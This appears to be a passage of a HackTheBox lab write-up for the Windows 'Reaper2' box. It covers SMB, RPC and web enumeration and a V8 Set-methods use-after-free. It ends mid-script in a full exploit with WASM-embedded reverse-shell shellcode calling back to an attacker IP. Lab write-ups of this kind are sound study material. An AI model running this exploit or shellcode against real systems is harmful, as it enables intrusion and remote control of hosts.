# Reaper2, Complete Penetration Testing Writeup

**Target:** `10.129.234.76` (`REAPER2`)
**OS:** Windows Server 2022 (build 10.0.20348)
**Difficulty:** Insane
**Pentester:** Ravenhex
**Authorization:** HackTheBox lab, explicit authorization for all testing.

---

## Table of Contents

1. [Box Overview](#box-overview)
2. [Executive Summary](#executive-summary)
3. [Phase 1, Reconnaissance & Enumeration](#phase-1-reconnaissance--enumeration)
4. [Phase 2, SMB Share Enumeration](#phase-2-smb-share-enumeration)
5. [Phase 3, RPC Interface Enumeration](#phase-3-rpc-interface-enumeration)
6. [Phase 4, Web Application Enumeration](#phase-4-web-application-enumeration)
7. [Phase 5, Initial Foothold: V8 Harmony Set Methods Type Confusion](#phase-5-initial-foothold-v8-harmony-set-methods-type-confusion)
8. [Phase 6, Foothold as the Web User](#phase-6-foothold-as-the-web-user)
9. [Phase 7, Exfiltrating the Kernel Driver](#phase-7-exfiltrating-the-kernel-driver)
10. [Phase 8, Reverse Engineering & Symbol Resolution](#phase-8-reverse-engineering--symbol-resolution)
11. [Phase 9, Privilege Escalation: Reaper.sys Kernel Exploit](#phase-9-privilege-escalation-reapersys-kernel-exploit)
12. [Complete Attack Chain](#complete-attack-chain)
13. [Vulnerabilities Found](#vulnerabilities-found)
14. [Tools Used](#tools-used)
15. [Final Flags](#final-flags)
16. [Mitigations](#mitigations)

---

## Box Overview

| Attribute | Value |
|---|---|
| **Name** | Reaper2 |
| **OS** | Windows Server 2022 (build 10.0.20348) |
| **Difficulty** | Insane |
| **IP** | `10.129.234.76` |
| **Hostname** | `REAPER2` |

---

## Executive Summary

Reaper2 is an Insane-rated Windows Server 2022 box whose entire attack surface, once SMB and RPC are ruled out, collapses onto a single custom web application. The chain goes from an exposed development share to kernel-mode SYSTEM through a real-world Chromium V8 bug and a custom vulnerable kernel driver:

1. A null-session SMB share (`software$`) exposes development artifacts: the running V8 binary (`d8.exe`), the vulnerable kernel driver (`Reaper.sys`), and supporting kernel binaries. This tells us exactly what engine and what driver we are attacking before we write a single exploit.
2. RPC enumeration (305 endpoints) confirms there is no coercion primitive (no EFSRPC, MS-RPRN, MS-DFSNM, MS-FSRVP) available without credentials, ruling out PetitPotam/PrinterBug/DFSCoerce/ShadowCoerce and confirming the web app on port 80 is the only viable entry point.
3. The "Reaper2 Calculator" web app on port 80 is actually a Server-Side JavaScript Injection point into a V8 12.2.0 (candidate) `d8` shell, confirmed via the HTML comment and `version()` output.
4. The `d8` sandbox is enumerated; no OS execution primitive exists (`os.system` is not a function), but `write()` and `WebAssembly` are both available.
5. The box exploits a real Harmony `Set` methods **use-after-free / type confusion** bug (reproduced from the Chromium bug report and a Korean write-up on `symmetricDifference`), chained into an `addrof`/arbitrary-read-write primitive and finally into WASM-based shellcode execution, giving a reverse shell as `reaper2\www`.
6. The user flag is read, then `Reaper.sys` and `ntoskrnl.exe` are exfiltrated over an attacker-controlled SMB server for offline analysis.
7. Symbol resolution against the matching `ntkrnlmp.pdb` confirms gadget offsets for build 20348. A custom kernel exploit reads the `IA32_LSTAR` MSR through the driver to defeat kASLR, builds a fake stack and ROP chain that clears the SMEP bit on the shellcode page, and pivots execution into kernel-mode shellcode that steals the SYSTEM token from PID 4.
8. The exploit returns cleanly to user mode (no BSOD) via a `TrapFrame`-aware `sysretq`, giving `nt authority\system` and the root flag.

**Impact:** Full compromise of the Reaper2 host, starting from an unauthenticated null-session SMB listing.

---

## Phase 1, Reconnaissance & Enumeration

### 1.1 Initial Nmap Scan

**Objective:** identify open services, versions, and any hints at the operating system.

```bash
nmap -A 10.129.234.76
```

<details>
<summary><strong>Full Output</strong> (click to expand)</summary>

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-06 09:18 +0500
Nmap scan report for 10.129.234.76 (10.129.234.76)
Host is up (0.35s latency).
Not shown: 996 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: Reaper2 Calculator
135/tcp  open  msrpc         Microsoft Windows RPC
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-06T04:17:34+00:00; -1m41s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: REAPER2
|   NetBIOS_Domain_Name: REAPER2
|   NetBIOS_Computer_Name: REAPER2
|   DNS_Domain_Name: Reaper2
|   DNS_Computer_Name: Reaper2
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-06T04:16:54+00:00
| ssl-cert: Subject: commonName=Reaper2
| Not valid before: 2026-12-05T04:09:25
|_Not valid after:  2027-06-06T04:09:25
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|10|11|2012|2016 (89%)
OS CPE: cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_10 cpe:/o:microsoft:windows_11 cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:windows_server_2016
Aggressive OS guesses: Microsoft Windows Server 2022 (89%), Microsoft Windows 10 1703 or Windows 11 21H2 - 23H2 (85%), Microsoft Windows Server 2012 R2 (85%), Microsoft Windows Server 2016 (85%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_clock-skew: mean: -1m41s, deviation: 0s, median: -1m41s
| smb2-time: 
|   date: 2026-12-06T04:16:55
|_  start_date: N/A

TRACEROUTE (using port 80/tcp)
HOP RTT       ADDRESS
1   534.86 ms 10.10.14.1 (10.10.14.1)
2   535.28 ms 10.129.234.76 (10.129.234.76)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 75.30 seconds
```
</details>

**Interpretation:**

| Port | Meaning |
|---|---|
| 80 | Microsoft IIS 10.0, title **"Reaper2 Calculator"** — a custom web application, almost certainly the intended entry point on an Insane box. |
| 135 | MSRPC. Worth dumping the endpoint list. |
| 445 | SMB. Signing is enabled but **not required** — a relay precondition, flagged for later. |
| 3389 | RDP. The certificate leaks the hostname **REAPER2** and build **10.0.20348** — Windows Server 2022. |
| 996 filtered ports | Dynamic RPC ports are almost certainly blocked by the firewall. |

**Confirmed:** Windows Server 2022, with the only custom application being the calculator on port 80.

---

## Phase 2, SMB Share Enumeration

### 2.1 Null-Session Share Listing

```bash
smbclient -L //10.129.234.76/ -N
```

<details>
<summary><strong>Full Output</strong></summary>

```
        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        software$       Disk      software developement share
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to 10.129.234.76 failed (Error NT_STATUS_IO_TIMEOUT)
Unable to connect with SMB1 -- no workgroup available
```
</details>

The share **`software$`** is clearly the development artifact share — this is the intelligence goldmine for the rest of the box. The trailing `NT_STATUS_IO_TIMEOUT` is just `smbclient` falling back to SMB1 for the workgroup listing; it's harmless and does not affect the share listing above.

### 2.2 Browsing `software$`

```bash
smbclient //10.129.234.76/software$ -N
```

<details>
<summary><strong>Full Output</strong></summary>

```
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Mon Apr 29 00:31:48 2024
  ..                                DHS        0  Thu Apr 17 05:15:52 2025
  kernel                              D        0  Sun Apr 28 17:26:32 2024
  v8_debug                            D        0  Fri May 10 00:33:23 2024
  v8_release                          D        0  Sun Apr 28 14:39:11 2024

                6126847 blocks of size 4096. 2608921 blocks available
smb: \> cd kernel
smb: \kernel\> ls
  .                                   D        0  Sun Apr 28 17:26:32 2024
  ..                                  D        0  Mon Apr 29 00:31:48 2024
  kernel32.dll                        A   782512  Fri Apr 12 13:20:12 2024
  Reaper.sys                          A     8944  Sat Apr 27 16:31:16 2024

                6126847 blocks of size 4096. 2608904 blocks available
smb: \kernel\> cd ../v8_debug
smb: \v8_debug\> ls
  .                                   D        0  Fri May 10 00:33:23 2024
  ..                                  D        0  Mon Apr 29 00:31:48 2024
  v8_debug.zip                        A 132230469  Fri May 10 00:32:03 2024

                6126847 blocks of size 4096. 2608904 blocks available
smb: \v8_debug\> mget *
Get file v8_debug.zip? yes
parallel_read returned NT_STATUS_IO_TIMEOUT
NT_STATUS_CONNECTION_DISCONNECTED listing \v8_debug\*
smb: \v8_debug\> getting file \v8_debug\v8_debug.zip of size 132230469 as v8_debug.zip The connection is disconnected now: NT_STATUS_CONNECTION_DISCONNECTED
```
</details>

We also listed the `v8_release` folder:

<details>
<summary><strong>Full Output</strong></summary>

```
smbclient //10.129.234.76/software$ -N
Try "help" to get a list of possible commands.
smb: \> cd v8_release 
smb: \v8_release\> ls
  .                                   D        0  Sun Apr 28 14:39:11 2024
  ..                                  D        0  Mon Apr 29 00:31:48 2024
  d8.exe                              A 24743936  Mon Apr 22 21:59:54 2024
  snapshot_blob.bin                   A   305782  Mon Apr 22 21:59:52 2024

                6126847 blocks of size 4096. 2608904 blocks available
smb: \v8_release\>
```
</details>

**Interpretation:**

- `kernel/` contains `Reaper.sys` (the vulnerable kernel driver) and `kernel32.dll`.
- `v8_debug/` contains `v8_debug.zip` — 132 MB of V8 source and build artifacts.
- `v8_release/` contains `d8.exe` and `snapshot_blob.bin` — the exact V8 shell binary running on the target.
- The `mget *` on `v8_debug.zip` timed out purely because of file size, not a permission issue.

We also attempted to download and rename `Reaper.sys` directly:

```
smb: \kernel\> rename Reaper.sys Reaper.txt
NT_STATUS_ACCESS_DENIED renaming files \kernel\Reaper.sys -> \kernel\Reaper.txt 
```

The share is read-only for the guest session on that file. This is fine — `Reaper.sys` and `ntoskrnl.exe` were obtained later directly from the target after a shell was established (see [Phase 7](#phase-7-exfiltrating-the-kernel-driver)).

---

## Phase 3, RPC Interface Enumeration

### 3.1 Dumping the Endpoint List

**Objective:** check for coercion primitives before committing to the web app as the entry point.

```bash
impacket-rpcdump 10.129.234.76
```

The scan returned 305 endpoints total:

```
[*] Received 305 endpoints.
```

Relevant excerpts:

<details>
<summary><strong>SAMR</strong></summary>

```
Protocol: [MS-SAMR]: Security Account Manager (SAM) Remote Protocol 
Provider: samsrv.dll 
UUID    : 12345778-1234-ABCD-EF00-0123456789AC v1.0 
Bindings: 
          ncacn_ip_tcp:10.129.234.76[49664]
          ncalrpc:[samss lpc]
          ncalrpc:[SidKey Local End Point]
          ncalrpc:[protected_storage]
          ncalrpc:[lsasspirpc]
          ncalrpc:[lsapolicylookup]
          ncalrpc:[LSA_EAS_ENDPOINT]
          ncalrpc:[LSA_IDPEXT_ENDPOINT]
          ncalrpc:[lsacap]
          ncalrpc:[LSARPC_ENDPOINT]
          ncalrpc:[securityevent]
          ncalrpc:[audit]
          ncacn_np:\\REAPER2[\pipe\lsass]
```
</details>

<details>
<summary><strong>MS-SCMR (Service Control Manager)</strong></summary>

```
Protocol: [MS-SCMR]: Service Control Manager Remote Protocol 
Provider: services.exe 
UUID    : 367ABB81-9844-35F1-AD32-98F038001003 v2.0 
Bindings: 
          ncacn_ip_tcp:10.129.234.76[61840]
```
</details>

<details>
<summary><strong>MS-TSCH (Task Scheduler)</strong></summary>

```
Protocol: [MS-TSCH]: Task Scheduler Service Remoting Protocol 
Provider: schedsvc.dll 
UUID    : 86D35949-83C9-4044-B424-DB363231FD0C v1.0 
Bindings: 
          ncacn_ip_tcp:10.129.234.76[49667]
          ncalrpc:[LRPC-1d3be841f8c0ba8dd4]
          ncalrpc:[ubpmtaskhostchannel]
          ncacn_np:\\REAPER2[\PIPE\atsvc]
          ncalrpc:[LRPC-96cf68c99be907dca6]
```
</details>

<details>
<summary><strong>MS-EVEN6 (Event Log)</strong></summary>

```
Protocol: [MS-EVEN6]: EventLog Remoting Protocol 
Provider: wevtsvc.dll 
UUID    : F6BEAFF7-1E19-4FBB-9F8F-B89E2018337C v1.0 Event log TCPIP
Bindings: 
          ncacn_ip_tcp:10.129.234.76[49666]
          ncacn_np:\\REAPER2[\pipe\eventlog]
          ncalrpc:[eventlog]
```
</details>

<details>
<summary><strong>MS-RSP (Remote Shutdown)</strong></summary>

```
Protocol: [MS-RSP]: Remote Shutdown Protocol 
Provider: wininit.exe 
UUID    : D95AFE70-A6D5-4259-822E-2C84DA1DDB0D v1.0 
Bindings: 
          ncacn_ip_tcp:10.129.234.76[49665]
          ncalrpc:[WindowsShutdown]
          ncacn_np:\\REAPER2[\PIPE\InitShutdown]
          ncalrpc:[WMsgKRpc09E3A0]
```
</details>

**Interpretation:**

- 305 endpoints is a default Windows Server 2022 RPC surface — nothing has been hardened or trimmed.
- Crucially, the coercion primitives **EFSRPC, MS-RPRN, MS-DFSNM, and MS-FSRVP are all absent**. PetitPotam, PrinterBug, DFSCoerce, and ShadowCoerce are all dead on this box.
- SAMR, MS-SCMR, MS-TSCH, and MS-EVEN6 are present but require credentials we don't have yet.
- The "SMB signing not required" finding from the Nmap scan is therefore a hint for later, not an entry point by itself.

**Conclusion:** the entry point is the web app on port 80. The RPC surface is post-exploitation toolkit, not initial access.

---

## Phase 4, Web Application Enumeration

### 4.1 Fetching the Calculator Page

```bash
curl -i http://10.129.234.76/
```

<img src="../poc/reaper_calculator.png" alt="Reaper2 Calculator web application" width="600">

<details>
<summary><strong>Full HTML Body</strong></summary>

```html
<html xmlns="#">
<head><title>
	Reaper2 Calculator
</title><link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap@3.3.7/dist/css/bootstrap.min.css" integrity="sha384-BVYiiSIFeK1dGmJRAkycuHAHRg32OmUcww7on3RYdg4Va+PmSTsz/K68vbdEjh4u" crossorigin="anonymous" />
    <style>
        body {
            background-color: #F0F0F0;
            color: #fff;
        }
        .container {
            max-width: 800px;
            padding: 20px;
	    margin-top: 20px;
            background-color: #444;
            border: 1px solid #333;
            border-radius: 10px;
            box-shadow: 0 0 10px rgba(0, 0, 0, 0.5);
        }
        .form-group {
            margin-bottom: 20px;
        }
        .form-control {
            background-color: #444;
            border: 1px solid #333;
            color: #fff;
        }
        .btn-primary {
            background-color: #666;
            border: 1px solid #333;
            color: #fff;
        }
        #resultDiv {
            font-size: 24px;
            font-weight: bold;
            margin-top: 20px;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>Reaper2 Calculator</h1>	
        <p>Solve any math problem with the power of v8!</p>
	<!-- powered by V8 version 12.2.0 -->
        <form method="post" action="./" id="calcForm">
<div class="aspNetHidden">
<input type="hidden" name="__VIEWSTATE" id="__VIEWSTATE" value="/wEPDwUKLTU2NTIyMjAwNWRk2YBEDk8GFf25Kw3jY9sN74SRPompSKJlELahWqqyRG0=" />
</div>

<div class="aspNetHidden">

	<input type="hidden" name="__VIEWSTATEGENERATOR" id="__VIEWSTATEGENERATOR" value="90059987" />
	<input type="hidden" name="__EVENTVALIDATION" id="__EVENTVALIDATION" value="/wEdAANqgkcDktXkiny6d6tfrLo6WIMcbEni5y5b+ntwXbVltobJYfm7OQhutQ1xzeo/gD1r0OEZ68WZfxWQumvNf7x2frrQqRlgIm8EL3ZG0NFfTA==" />
</div>
            <div class="form-group">
                <label for="expression">Enter an expression:</label>
                <textarea name="expressionTextBox" rows="5" cols="20" id="expressionTextBox" class="form-control" placeholder="Example expression: let a = 41 + 1; console.log(a);" style="height:300px;">
</textarea>
            </div>
            <input type="submit" name="calculateButton" value="Calculate" id="calculateButton" class="btn btn-primary" />            
        </form>
	<div id="resultDiv"></div>
    </div>
</body>
</html>
```
</details>

**Interpretation:**

- The page is wrapped in ASP.NET (`__VIEWSTATE`, `__VIEWSTATEGENERATOR`, `__EVENTVALIDATION`), but there is a tell-tale comment: `<!-- powered by V8 version 12.2.0 -->`.
- The textarea placeholder, `let a = 41 + 1; console.log(a);`, confirms this is not a math calculator — it evaluates raw JavaScript.
- This is a **Server-Side JavaScript Injection** point into a `d8` shell.

### 4.2 Confirming the V8 Version

**Payload submitted into the textarea:**
```javascript
print(version());
```

**Rendered result:**
```
12.2.0 (candidate)
```

The `candidate` tag is the key detail — this is the exact build where the Harmony Set Methods type confusion was reported.

### 4.3 Enumerating the Sandbox Globals

**Payload:**
```javascript
console.log(Object.getOwnPropertyNames(this).join(', '));
```

<img src="../poc/whatavalibe.png" alt="Enumerating the d8 sandbox globals" width="600">

<details>
<summary><strong>Full Output</strong></summary>

```
Object, Function, Array, Number, parseFloat, parseInt, Infinity, NaN, undefined, Boolean, String, Symbol, Date, Promise, RegExp, Error, AggregateError, EvalError, RangeError, ReferenceError, SyntaxError, TypeError, URIError, globalThis, JSON, Math, Intl, ArrayBuffer, Atomics, Uint8Array, Int8Array, Uint16Array, Int16Array, Uint32Array, Int32Array, Float32Array, Float64Array, Uint8ClampedArray, BigUint64Array, BigInt64Array, DataView, Map, BigInt, Set, WeakMap, WeakSet, Proxy, Reflect, FinalizationRegistry, WeakRef, decodeURI, decodeURIComponent, encodeURI, encodeURIComponent, escape, unescape, eval, isFinite, isNaN, console, version, print, printErr, write, writeFile, read, readbuffer, readline, load, setTimeout, quit, testRunner, Realm, performance, Worker, os, d8, SharedArrayBuffer, WebAssembly, arguments
```
</details>

**Interpretation:**

- We have `os`, `read`, `write`, `load`, `WebAssembly`, `SharedArrayBuffer`, `ArrayBuffer`, `DataView`, `BigUint64Array` — the full `d8` toolkit.
- We do **not** have Node.js globals (`process`, `global`, `require`). This is the V8 `d8` shell, not Node.

### 4.4 Checking for an OS Execution Primitive

**Payload:**
```javascript
console.log(os.system('whoami'));
```

**Full Output:**
```
C:\temp\data.js:1: TypeError: os.system is not a function
console.log(os.system('whoami'));
               ^
TypeError: os.system is not a function
    at C:\temp\data.js:1:16
```

We enumerated `os` and `d8` directly:

**Payload:**
```javascript
console.log(Object.getOwnPropertyNames(os).join(', '));
console.log(Object.getOwnPropertyNames(d8).join(', '));
```

**Full Output:**
```
name, d8Path
name, d8Path
```

`os` only exposes metadata — there are no execution methods. `d8.d8Path` also returned `undefined`.

### 4.5 Testing `read()` and `write()`

**Payload:**
```javascript
write('C:\\temp\\pwned.txt', 'It works!');
console.log(read('C:\\temp\\pwned.txt'));
```

**Full Output:**
```
C:\temp\pwned.txt It works!C:\temp\data.js:2: Error: Error loading file: C:\temp\pwned.txt
console.log(read('C:\\temp\\pwned.txt'));
            ^
Error: Error loading file: C:\temp\pwned.txt
    at C:\temp\data.js:2:13
```

**Interpretation:** `write()` works — the file was successfully written to `C:\temp\pwned.txt`. `read()` fails only because it is meant to load and execute a JavaScript file, not read arbitrary file contents, and `It works!` is not valid JavaScript.

**Conclusion at this point:**

- Arbitrary JavaScript execution inside a V8 12.2.0 candidate `d8` shell.
- `write()` and `WebAssembly` are both available.
- No easy OS command execution primitive exists in the sandbox.
- The next step has to be a V8 engine bug. The HTML comment names V8 12.2.0, and the box hints at "type confusion in Harmony Set methods" — this points directly at a known Chromium bug.

---

## Phase 5, Initial Foothold: V8 Harmony Set Methods Type Confusion

### 5.1 Theory: What Is the Vulnerability?

The bug lives in `src/builtins/set-symmetric-difference.tq` (and the identical pattern appears in `set-intersection.tq`, `set-difference.tq`, `set-is-subset-of.tq`, `set-is-superset-of.tq`, and `set-is-disjoint-from.tq`).

The vulnerable code is conceptually:

```torque
// STEP 1: Grab a pointer to the receiver's internal table
const table = Cast<OrderedHashSet>(o.table);

// STEP 2: Call other.keys() — this runs attacker-controlled JavaScript
let keysIter = GetKeysIterator(otherRec.object, otherRec.keys);

// STEP 3: Later, use the stale table pointer
```

This is a **use-after-free**. Step 1 saves a pointer to the receiver `Set`'s internal hash table. Step 2 calls `other.keys()`, which is attacker-controlled JavaScript. If the attacker's `keys()` getter calls `receiver.clear()`, V8 reallocates the receiver's table and frees the old one. V8 then uses the stale pointer from Step 1 — type confusion.

The crash manifests as a Torque assert failure:

```
CSA_DCHECK failed: Torque assert 'Is<A>(o)' failed [src/builtins/cast.tq:830] [../../src/builtins/set-intersection.tq:31]
```

The minimal proof of concept from the Chromium report:

```javascript
let a = new Set();
let b = new Set();
Object.defineProperty(b, 'size', {
    get: () => {
        a.clear();
        return 0;
    }
});
a.intersection(b);
```

For our exploit we use `symmetricDifference` instead, whose flow is described in a Korean write-up:

```javascript
let receiver = new Set();
let other = new Set();

other.keys = () => {
    receiver.clear();
    return other[Symbol.iterator]();
};

let result = receiver.symmetricDifference(other);
```

### 5.2 The Full Exploit Chain

1. Trigger the bug with `symmetricDifference`, causing `result.table` to point to freed memory.
2. Heap-groom the freed memory by creating a `[1.1, 2.2, 3.3]` array (`fake_arr_struct`) and writing a fake `JSArray` structure into the freed slot.
3. Delete elements from `result` to decrement the stale table's `elements` field, so `result.size` returns the fake array.
4. Use the fake array as an arbitrary read/write primitive (`aar` and `aaw`).
5. Leak the address of `fake_arr` and `obj_arr` by scanning memory for a marker.
6. Implement `addrof` to leak the address of any object.
7. Generate a WASM module whose `f64.const` instructions encode Windows x64 reverse-shell shellcode.
8. Use `addrof` and `aar` to find the WASM instance's jump table, then `aaw` to overwrite the jump table entry to point to the shellcode.
9. Call the WASM export — execution jumps to our shellcode, giving a reverse shell.

### 5.3 The Full Exploit Script

This is the complete script pasted into the Reaper2 Calculator textarea, adapted for attacker IP `10.10.15.202` and port `4444`.

```javascript
// ═══════════════════════════════════════════════════════════════
// REAPER2 V8 HARMONY SET EXPLOIT
// Attacker: 10.10.15.202:4444
// Target:   http://10.129.77.47/
// ═══════════════════════════════════════════════════════════════

/* ========== HELPERS ========== */
let fi_buf = new ArrayBuffer(8);
let f_buf = new Float64Array(fi_buf);
let i_buf = new BigUint64Array(fi_buf);

function ftoi(f) { f_buf[0] = f; return i_buf[0]; }
function itof(i) { i_buf[0] = i; return f_buf[0]; }
function hex(i)  { return '0x' + i.toString(16); }

/* ========== PHASE 1: TRIGGER THE BUG ========== */
let receiver = new Set();
let other = new Set();

for (let i = 0; i < 32; i++) { receiver.add(i); }

let fake_arr_struct;
let obj_arr;

other.keys = () => {
    fake_arr_struct = [1.1, 2.2, 3.3];
    receiver.add(32);
    obj_arr = [{}];
    return other[Symbol.iterator]();
};

let result = receiver.symmetricDifference(other);

/* ========== PHASE 2: FAKE ARRAY ========== */
let map = 0x18ed71n;        // PACKED_DOUBLE_ELEMENTS (V8 12.2.0 Windows)
let properties = 0x6cdn;    // FixedArray[0]
let elements = 0x41414141n;
let length = 1n << 1n;

fake_arr_struct[1] = itof(map | properties << 32n);
fake_arr_struct[2] = itof(elements | length << 32n);

for (let i = 0; i < 0x10; i++) { result.delete(i); }

let fake_arr = result.size;

/* ========== PHASE 3: ARBITRARY READ/WRITE ========== */
function aar(addr) {
    elements = addr - 8n + 1n;
    fake_arr_struct[2] = itof(elements | length << 32n);
    return fake_arr[0];
}

function aaw(addr, value) {
    elements = addr - 8n + 1n;
    fake_arr_struct[2] = itof(elements | length << 32n);
    fake_arr[0] = itof(value);
}

/* ========== PHASE 4: LEAK ADDRESSES ========== */
let marker;
let leaked;

marker = 0x4141414141414141n;
fake_arr_struct[0] = itof(marker);
let fake_arr_addr = 0x4a000n;
for (let i = 0; i < 0x1000; i++) {
    leaked = ftoi(aar(fake_arr_addr));
    if (leaked == marker) break;
    fake_arr_addr += 4n;
}
fake_arr_addr += 8n;
console.log('[+] fake_arr_addr: ' + hex(fake_arr_addr));

marker = fake_arr_addr + 1n;
obj_arr[0] = fake_arr;
let obj_arr_addr = fake_arr_addr + 0x30n;
for (let i = 0; i < 0x1000; i++) {
    leaked = ftoi(aar(obj_arr_addr)) & 0xffffffffn;
    if (leaked == marker) break;
    obj_arr_addr += 4n;
}
console.log('[+] obj_arr_addr: ' + hex(obj_arr_addr));

/* ========== PHASE 5: addrof ========== */
function addrof(obj) {
    obj_arr[0] = obj;
    return ftoi(aar(obj_arr_addr)) & 0xffffffffn;
}

/* ========== PHASE 6: WASM SHELLCODE ========== */
// Replace the array below with the output of wasm_shell_gen.py
let sc = [0, 97, 115, 109, 1, 0, 0, 0, 1, 4, 1, 96, 0, 0, 3, 2, 1, 0, 7, 8, 1, 4, 109, 97, 105, 110, 0, 0, 10, 129, 7, 1, 254, 6, 0, 68, 72, 49, 219, 144, 144, 144, 235, 7, 68, 65, 184, 52, 18, 0, 0, 235, 7, 68, 232, 0, 0, 0, 0, 144, 235, 7, 68, 91, 144, 144, 144, 144, 144, 235, 7, 68, 72, 131, 195, 127, 144, 144, 235, 7, 68, 72, 131, 195, 125, 144, 144, 235, 7, 68, 72, 131, 195, 123, 144, 144, 235, 7, 68, 72, 131, 195, 2, 144, 144, 235, 12, 68, 72, 137, 218, 144, 144, 144, 235, 12, 68, 72, 131, 195, 1, 144, 144, 235, 12, 68, 102, 139, 3, 144, 144, 144, 235, 12, 68, 102, 68, 57, 192, 144, 144, 235, 12, 68, 117, 194, 144, 144, 144, 144, 235, 12, 68, 76, 139, 11, 144, 144, 144, 235, 12, 68, 73, 193, 233, 16, 144, 144, 235, 12, 68, 76, 137, 10, 144, 144, 144, 235, 12, 68, 72, 131, 194, 6, 144, 144, 235, 12, 68, 72, 131, 195, 7, 144, 144, 235, 12, 68, 65, 255, 192, 144, 144, 144, 235, 12, 68, 102, 65, 129, 248, 129, 18, 235, 15, 68, 15, 133, 27, 255, 255, 255, 235, 15, 68, 144, 144, 144, 144, 144, 144, 235, 15, 68, 52, 18, 144, 252, 72, 131, 228, 240, 68, 53, 18, 232, 192, 0, 0, 0, 65, 68, 54, 18, 81, 65, 80, 82, 81, 86, 68, 55, 18, 72, 49, 210, 101, 72, 139, 68, 56, 18, 82, 96, 72, 139, 82, 24, 68, 57, 18, 72, 139, 82, 32, 72, 139, 68, 58, 18, 114, 80, 72, 15, 183, 74, 68, 59, 18, 74, 77, 49, 201, 72, 49, 68, 60, 18, 192, 172, 60, 97, 124, 2, 68, 61, 18, 44, 32, 65, 193, 201, 13, 68, 62, 18, 65, 1, 193, 226, 237, 82, 68, 63, 18, 65, 81, 72, 139, 82, 32, 68, 64, 18, 139, 66, 60, 72, 1, 208, 68, 65, 18, 139, 128, 136, 0, 0, 0, 68, 66, 18, 72, 133, 192, 116, 103, 72, 68, 67, 18, 1, 208, 80, 139, 72, 24, 68, 68, 18, 68, 139, 64, 32, 73, 1, 68, 69, 18, 208, 227, 86, 72, 255, 201, 68, 70, 18, 65, 139, 52, 136, 72, 1, 68, 71, 18, 214, 77, 49, 201, 72, 49, 68, 72, 18, 192, 172, 65, 193, 201, 13, 68, 73, 18, 65, 1, 193, 56, 224, 117, 68, 74, 18, 241, 76, 3, 76, 36, 8, 68, 75, 18, 69, 57, 209, 117, 216, 88, 68, 76, 18, 68, 139, 64, 36, 73, 1, 68, 77, 18, 208, 102, 65, 139, 12, 72, 68, 78, 18, 68, 139, 64, 28, 73, 1, 68, 79, 18, 208, 65, 139, 4, 136, 72, 68, 80, 18, 1, 208, 65, 88, 65, 88, 68, 81, 18, 94, 89, 90, 65, 88, 65, 68, 82, 18, 89, 65, 90, 72, 131, 236, 68, 83, 18, 32, 65, 82, 255, 224, 88, 68, 84, 18, 65, 89, 90, 72, 139, 18, 68, 85, 18, 233, 87, 255, 255, 255, 93, 68, 86, 18, 73, 190, 119, 115, 50, 95, 68, 87, 18, 51, 50, 0, 0, 65, 86, 68, 88, 18, 73, 137, 230, 72, 129, 236, 68, 89, 18, 160, 1, 0, 0, 73, 137, 68, 90, 18, 229, 73, 188, 2, 0, 17, 68, 91, 18, 92, 10, 10, 15, 202, 65, 68, 92, 18, 84, 73, 137, 228, 76, 137, 68, 93, 18, 241, 65, 186, 76, 119, 38, 68, 94, 18, 7, 255, 213, 76, 137, 234, 68, 95, 18, 104, 1, 1, 0, 0, 89, 68, 96, 18, 65, 186, 41, 128, 107, 0, 68, 97, 18, 255, 213, 80, 80, 77, 49, 68, 98, 18, 201, 77, 49, 192, 72, 255, 68, 99, 18, 192, 72, 137, 194, 72, 255, 68, 100, 18, 192, 72, 137, 193, 65, 186, 68, 101, 18, 234, 15, 223, 224, 255, 213, 68, 102, 18, 72, 137, 199, 106, 16, 65, 68, 103, 18, 88, 76, 137, 226, 72, 137, 68, 104, 18, 249, 65, 186, 153, 165, 116, 68, 105, 18, 97, 255, 213, 72, 129, 196, 68, 106, 18, 64, 2, 0, 0, 73, 184, 68, 107, 18, 99, 109, 100, 0, 0, 0, 68, 108, 18, 0, 0, 65, 80, 65, 80, 68, 109, 18, 72, 137, 226, 87, 87, 87, 68, 110, 18, 77, 49, 192, 106, 13, 89, 68, 111, 18, 65, 80, 226, 252, 102, 199, 68, 112, 18, 68, 36, 84, 1, 1, 72, 68, 113, 18, 141, 68, 36, 24, 198, 0, 68, 114, 18, 104, 72, 137, 230, 86, 80, 68, 115, 18, 65, 80, 65, 80, 65, 80, 68, 116, 18, 73, 255, 192, 65, 80, 73, 68, 117, 18, 255, 200, 77, 137, 193, 76, 68, 118, 18, 137, 193, 65, 186, 121, 204, 68, 119, 18, 63, 134, 255, 213, 72, 49, 68, 120, 18, 210, 72, 255, 202, 139, 14, 68, 121, 18, 65, 186, 8, 135, 29, 96, 68, 122, 18, 255, 213, 187, 205, 100, 159, 68, 123, 18, 104, 65, 186, 166, 149, 189, 68, 124, 18, 157, 255, 213, 72, 131, 196, 68, 125, 18, 40, 60, 6, 124, 10, 128, 68, 126, 18, 251, 224, 117, 5, 187, 71, 68, 127, 18, 19, 114, 111, 106, 0, 89, 68, 128, 18, 65, 137, 218, 255, 213, 144, 15, 11];

let wasmCode = new Uint8Array(sc);
let wasmModule = new WebAssembly.Module(wasmCode);
let wasmInstance = new WebAssembly.Instance(wasmModule);
let main = wasmInstance.exports.main;

let wasmInstance_addr = addrof(wasmInstance);
